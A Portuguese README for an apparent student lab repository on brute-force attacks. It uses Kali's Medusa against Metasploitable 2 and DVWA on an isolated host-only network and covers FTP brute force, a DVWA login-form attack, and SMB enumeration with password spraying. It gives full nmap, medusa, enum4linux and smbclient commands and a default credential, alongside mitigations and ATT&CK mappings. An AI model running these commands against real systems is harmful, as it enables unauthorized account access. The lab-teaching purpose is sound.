# Laboratório de Força Bruta com Kali Linux + Medusa

> ⚠️ **Escopo e ética deste repositório**
> Todos os testes abaixo foram (ou devem ser) executados exclusivamente contra **máquinas virtuais intencionalmente vulneráveis** (Metasploitable 2, DVWA) em uma **rede host-only isolada**, sem conexão com a internet ou com qualquer sistema de terceiros. Os comandos e wordlists aqui documentados **não devem ser usados contra sistemas sem autorização explícita por escrito**. Isso é crime (no Brasil, enquadrado na Lei 12.737/2012 e no Marco Civil da Internet, além de legislações equivalentes em outros países).

## Objetivo

Demonstrar, em ambiente controlado, como ataques de força bruta funcionam contra três superfícies diferentes — **FTP**, **formulário web (DVWA)** e **SMB** — usando o Medusa, e documentar as respectivas medidas de mitigação.

## 1. Configuração do ambiente

### Topologia

| VM | Papel | IP (exemplo) |
|---|---|---|
| Kali Linux | Atacante | 192.168.56.10 |
| Metasploitable 2 | Alvo (FTP, SMB) | 192.168.56.20 |
| Metasploitable 2 (mesma VM, DVWA via Apache/PHP) | Alvo (web) | 192.168.56.20 |

### Passos no VirtualBox

1. Criar uma rede **host-only** (`VirtualBox > Arquivo > Gerenciador de Rede Host-only > Criar`), por exemplo `vboxnet0` com range `192.168.56.0/24`.
2. Configurar a VM Kali: `Configurações > Rede > Adaptador 1 > Host-only Adapter (vboxnet0)`.
3. Configurar a VM Metasploitable 2 da mesma forma — **sem** adaptador NAT/Bridge ativo durante os testes, para garantir isolamento total.
4. Confirmar conectividade: a partir do Kali, `ping 192.168.56.20`.
5. Confirmar que o Metasploitable 2 **não tem rota para a internet** (`ip route` dentro dele deve mostrar apenas a rede interna).

### Verificação de isolamento (importante!)

```bash
# No Kali, antes de qualquer teste:
ip route
# Confirme que a única rota é para 192.168.56.0/24, nenhuma rota default
# apontando para sua rede doméstica/corporativa real.
```

## 2. Reconhecimento inicial

```bash
# Descobrir hosts ativos na rede host-only
nmap -sn 192.168.56.0/24

# Enumerar serviços e versões no alvo
nmap -sV -p- 192.168.56.20
```

Serviços relevantes esperados no Metasploitable 2: FTP (21), SSH (22), SMB (139/445), HTTP (80, onde roda o DVWA).

## 3. Cenário A — Força bruta em FTP

O Metasploitable 2 roda `vsftpd` por padrão. Testamos autenticação com uma wordlist simples de usuários e senhas.

```bash
medusa -h 192.168.56.20 \
       -U wordlists/usuarios.txt \
       -P wordlists/senhas.txt \
       -M ftp \
       -t 4
```

**Parâmetros:**
- `-h` → host alvo
- `-U` / `-P` → wordlists de usuário e senha
- `-M ftp` → módulo do serviço
- `-t 4` → 4 threads paralelas (manter baixo para não derrubar o serviço de teste)

**Resultado esperado:** o par `msfadmin:msfadmin` (credencial padrão conhecida do Metasploitable 2) deve ser validado como sucesso.

## 4. Cenário B — Automação de tentativas em formulário web (DVWA)

O DVWA possui um formulário de login HTML clássico. O módulo `http` do Medusa precisa dos campos exatos do formulário (inspecionados via navegador/Burp antes do ataque).

```bash
# Primeiro, inspecionar o formulário (view-source ou DevTools) para confirmar
# os nomes dos campos: username, password, Login, e o cookie de sessão/CSRF token.

medusa -h 192.168.56.20 \
       -U wordlists/usuarios.txt \
       -P wordlists/senhas.txt \
       -M http \
       -m DIR:/dvwa/login.php \
       -m FORM:"username=^USER^&password=^PASS^&Login=Login" \
       -t 4
```

> **Nota prática:** o DVWA costuma exigir um token anti-CSRF que muda a cada requisição, o que invalida ataques diretos de força bruta sem tratamento de sessão. Isso é, na prática, uma mitigação real — documentar essa dificuldade (e como ferramentas como Burp Suite Intruder lidam com isso via "grep/extract") é parte do aprendizado esperado neste desafio. Ajuste o nível de segurança do DVWA (`DVWA Security Level`) para `low` durante o teste inicial para focar no conceito de automação, depois repita em `medium`/`high` para observar as defesas entrando em ação.

## 5. Cenário C — Password spraying em SMB com enumeração de usuários

Password spraying é diferente de força bruta tradicional: em vez de testar muitas senhas para um usuário, testa-se **poucas senhas comuns contra muitos usuários**, para evitar bloqueio de conta por tentativas excessivas.

```bash
# Enumeração de usuários via SMB (Metasploitable 2 permite null session)
enum4linux -U 192.168.56.20

# Ou, alternativamente:
smbclient -L //192.168.56.20/ -N

# Password spraying com Medusa: uma senha comum contra vários usuários
medusa -h 192.168.56.20 \
       -U wordlists/usuarios.txt \
       -p "123456" \
       -M smbnt \
       -t 4
```

**Por que poucas senhas por usuário?** Em ambientes reais (Active Directory), muitas tentativas falhas na mesma conta disparam bloqueio (account lockout policy). Password spraying evita isso testando uma senha por vez, em todos os usuários, espaçando as tentativas.

## 6. Validação de acesso obtido

Sempre que uma credencial é validada com sucesso, documentar:
- Serviço e porta
- Usuário/senha encontrados
- Comando usado para confirmar o acesso (ex.: `ftp 192.168.56.20`, login manual no DVWA, `smbclient //192.168.56.20/share -U usuario`)
- Captura de tela do acesso bem-sucedido (pasta `/images`)

## 7. Mitigações recomendadas

| Vetor | Mitigação |
|---|---|
| FTP com credenciais fracas | Desabilitar login anônimo, exigir senhas fortes, preferir SFTP/FTPS com certificado |
| Força bruta em geral | Rate limiting, bloqueio progressivo (fail2ban), CAPTCHA em formulários web |
| Formulário web (DVWA) | Token anti-CSRF por sessão, MFA, WAF para detectar padrões de automação |
| SMB / enumeração de usuários | Desabilitar null sessions, restringir SMBv1, segmentar rede, auditoria de tentativas de login |
| Password spraying | Política de senha mínima robusta, MFA (torna a senha sozinha insuficiente), monitoramento de tentativas distribuídas entre contas (SIEM) |
| Geral | Autenticação multifator, logging centralizado, alertas de múltiplas falhas de login em curto intervalo |

## 8. Mapeamento MITRE ATT&CK

- **T1110.001 — Brute Force: Password Guessing**
- **T1110.003 — Brute Force: Password Spraying**
- **T1087 — Account Discovery** (enumeração via SMB)

## Estrutura do repositório

```
brute-force-lab/
├── README.md
├── wordlists/
│   ├── usuarios.txt
│   └── senhas.txt
└── images/          # capturas de tela dos testes (opcional)
```

## Reflexão final

Os três cenários mostram que "força bruta" não é uma técnica única: FTP é um ataque direto a um protocolo simples; o DVWA ilustra como mecanismos de sessão (CSRF token) já funcionam como mitigação de fato; e o SMB/password spraying mostra que a estratégia do atacante muda quando políticas de bloqueio de conta estão em vigor. A conclusão prática é que nenhuma mitigação isolada resolve o problema — a defesa eficaz combina MFA, rate limiting, monitoramento e políticas de senha, em camadas.
